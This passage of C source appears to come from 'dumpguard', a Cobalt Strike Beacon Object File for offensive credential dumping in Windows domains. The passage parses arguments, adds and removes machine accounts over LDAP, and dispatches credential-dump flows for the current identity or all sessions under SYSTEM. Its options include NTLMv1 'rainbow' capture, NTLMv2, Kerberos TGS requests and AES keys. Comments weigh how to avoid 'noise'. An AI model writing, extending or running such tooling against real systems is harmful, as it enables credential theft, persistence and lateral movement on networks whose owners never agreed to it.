        if (dcOverrideA) ansi_to_wide(dcOverrideA, acDc, 256);
        DgbAddComputerRun(acName[0] ? acName : NULL,
                         acDomain[0] ? acDomain : NULL,
                         acDc[0] ? acDc : NULL,
                         plainLdap);
        return;
    }

    //removecomputer mode: delete a machine account we created.
    //args: removecomputer <name> [domain] [ldap] [dc:<hostname>]
    //(name with or without trailing '$'; same bind path as addcomputer)
    if (removecomputer) {
        if (!DgbApiInit()) {
            BeaconPrintf(CALLBACK_ERROR, "[DGB] API initialisation failed");
            return;
        }
        BOOL plainLdap = FALSE;
        char* dcOverrideA = NULL;
        char* rcPos[8] = {0};
        int nRcPos = 0;
        for (int i = 0; i < npos; i++) {
            if (str_ieq(pos[i], "ldap")) { plainLdap = TRUE; continue; }
            if (str_istarts(pos[i], "dc:") && pos[i][3]) { dcOverrideA = pos[i] + 3; continue; }
            rcPos[nRcPos++] = pos[i];
        }
        wchar_t rcName[64];
        wchar_t rcDomain[256];
        wchar_t rcDc[256];
        rcName[0] = 0;
        rcDomain[0] = 0;
        rcDc[0] = 0;
        if (nRcPos > 0) ansi_to_wide(rcPos[0], rcName, 64);
        if (nRcPos > 1) ansi_to_wide(rcPos[1], rcDomain, 256);
        if (dcOverrideA) ansi_to_wide(dcOverrideA, rcDc, 256);
        DgbRemoveComputerRun(rcName[0] ? rcName : NULL,
                            rcDomain[0] ? rcDomain : NULL,
                            rcDc[0] ? rcDc : NULL,
                            plainLdap);
        return;
    }

    //positional forms (keywords already filtered out):
    //  plaintext mode (default):
    //    npos == 2: <user> <pass>      - domain defaults to the current
    //                                   token's DNS domain
    //    npos == 3: <domain> <user> <pass>
    //    npos == 4: <domain> <user> <pass> <spn>
    //  key mode (aes128:/aes256: given - the key material replaces
    //  the password positional):
    //    npos == 1: <user>
    //    npos == 2: <domain> <user>
    //    npos == 3: <domain> <user> <spn>
    //2 tokens is unambiguous per mode - never guess between domain/user
    char* domainA = NULL;
    char* usernameA = NULL;
    char* passwordA = NULL;
    char* spnA = NULL;

    if (g_dgbKeyMode != DGB_KEYMODE_NONE) {
        if (npos == 1) {
            usernameA = pos[0];
        } else if (npos == 2) {
            domainA = pos[0];
            usernameA = pos[1];
        } else if (npos == 3) {
            domainA = pos[0];
            usernameA = pos[1];
            spnA = pos[2];
        }
    } else if (npos == 2) {
        usernameA = pos[0];
        passwordA = pos[1];
    } else if (npos == 3) {
        domainA = pos[0];
        usernameA = pos[1];
        passwordA = pos[2];
    } else if (npos == 4) {
        domainA = pos[0];
        usernameA = pos[1];
        passwordA = pos[2];
        spnA = pos[3];
    }

    BOOL passOk = (g_dgbKeyMode != DGB_KEYMODE_NONE) || (passwordA && *passwordA);
    if (!usernameA || !*usernameA || !passOk) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] usage: dumpguard [domain] <username> <password> [spn] [verbose] [rainbow] [ntlmv2] [all] [luid:0x...] [legacyasreq] [kerbtgs tgs:<svc/host>] [aes128:<32hex> | aes256:<64hex>] | dumpguard triage [verbose]");
        if (g_dgbKeyMode != DGB_KEYMODE_NONE) {
            BeaconPrintf(CALLBACK_ERROR,
                "[DGB] %d positional token(s) given; key mode takes 1 (user), 2 (domain user) or 3 (+ spn)",
                npos);
        } else {
            BeaconPrintf(CALLBACK_ERROR,
                "[DGB] %d positional token(s) given; expected 2 (user pass), 3 (domain user pass) or 4 (+ spn)",
                npos);
        }
        return;
    }

    //convert to wide
    wchar_t domain[128];
    wchar_t username[128];
    wchar_t password[256];
    wchar_t spn[256];

    ansi_to_wide(usernameA, username, 128);
    ansi_to_wide(passwordA, password, 256);  //empty in key mode - unused

    if (g_dgbKeyMode != DGB_KEYMODE_NONE) {
        DGB_DBG("[DGB] key mode: mode=%d (etype %d), supplied key material (%u bytes)",
            g_dgbKeyMode,
            g_dgbKeyMode == DGB_KEYMODE_AES128 ? 17 : 18,
            g_dgbKeyLen);
    }

    if (domainA && *domainA) {
        ansi_to_wide(domainA, domain, 128);
    } else {
        //default the domain from the current token (NameDnsDomain). fails in
        //non-domain contexts - resolve_process_identity falls back to "?"
        wchar_t usrTmp[128];
        resolve_process_identity(domain, 128, usrTmp, 128);
        if (!domain[0] || domain[0] == L'?') {
            BeaconPrintf(CALLBACK_ERROR,
                "[DGB] cannot default the domain: the current token has no DNS domain "
                "(non-domain context?) - supply <domain> <user> <pass> explicitly");
            return;
        }
        DGB_DBG("[DGB] domain defaulting to %ls", domain);
    }

    //use provided spn or build from username
    if (spnA && *spnA) {
        ansi_to_wide(spnA, spn, 256);
    } else {
        build_spn(username, spn, 256);
    }

    DGB_DBG("[DGB] Domain: %ls", domain);
    DGB_DBG("[DGB] User: %ls", username);
    DGB_DBG("[DGB] SPN: %ls", spn);

    if (rainbow && ntlmv2) {
        BeaconPrintf(CALLBACK_OUTPUT,
            "[DGB] note: 'rainbow' applies to NTLMv1 only - NTLMv2 gets a random challenge");
    }

#ifndef DGB_PROD
    //binary canary: proves the .o loads, parses args, and that BeaconPrintf
    //flushes on a clean exit - fires before ANY API call
    if (g_ktStage == 0) {
        g_ktStopped = 1;
        BeaconPrintf(CALLBACK_OUTPUT,
            "[DGB] ktstage:0 - argument parse clean, exiting before any API call");
        return;
    }
#endif

    //init dynamic apis (run_dump_flow re-inits per identity; needed here for
    //the all-mode token-function check)
    if (!DgbApiInit()) {
        DGB_ERR( "[DGB] API initialisation failed");
        return;
    }

    //all-mode is SYSTEM-only: foreign token DACLs grant owner+SYSTEM full
    //control and Administrators query-only, with no privilege bypass on the
    //token-open path. a non-SYSTEM all-mode could only dump the caller's own
    //identity - which self-mode does without the sweep. reject before the
    //cert generation so a refused run makes no noise at all
    if (allMode && !token_user_is_system()) {
        BeaconPrintf(CALLBACK_ERROR,
            "[DGB] all: needs SYSTEM (foreign token DACLs grant administrators query-only) - "
            "drop 'all' to dump the current identity");
        return;
    }

    //generate the runtime self-signed cert ONCE per run - reused across
    //identities in all-mode (each flow is independent; regenerating per
    //identity only adds noise/time). no fallback to a static blob
    DGB_RUN_CERT runCert;
    if (!dgb_make_run_cert(&runCert)) {
        return;
    }

    if (allMode || g_targetLuidSet) {
        run_dump_all(domain, username, password, spn, rainbow, ntlmv2, &runCert,
            kerbtgs, g_tgsSpn, g_tgsDomain, g_targetLuidSet, g_targetLuid);
    } else {
        run_dump_flow(domain, username, password, spn, rainbow, ntlmv2, &runCert,
            kerbtgs, g_tgsSpn, g_tgsDomain);
    }

    //free the cert context + pubkey copy on all completed paths
    dgb_free_run_cert(&runCert);
}
#endif
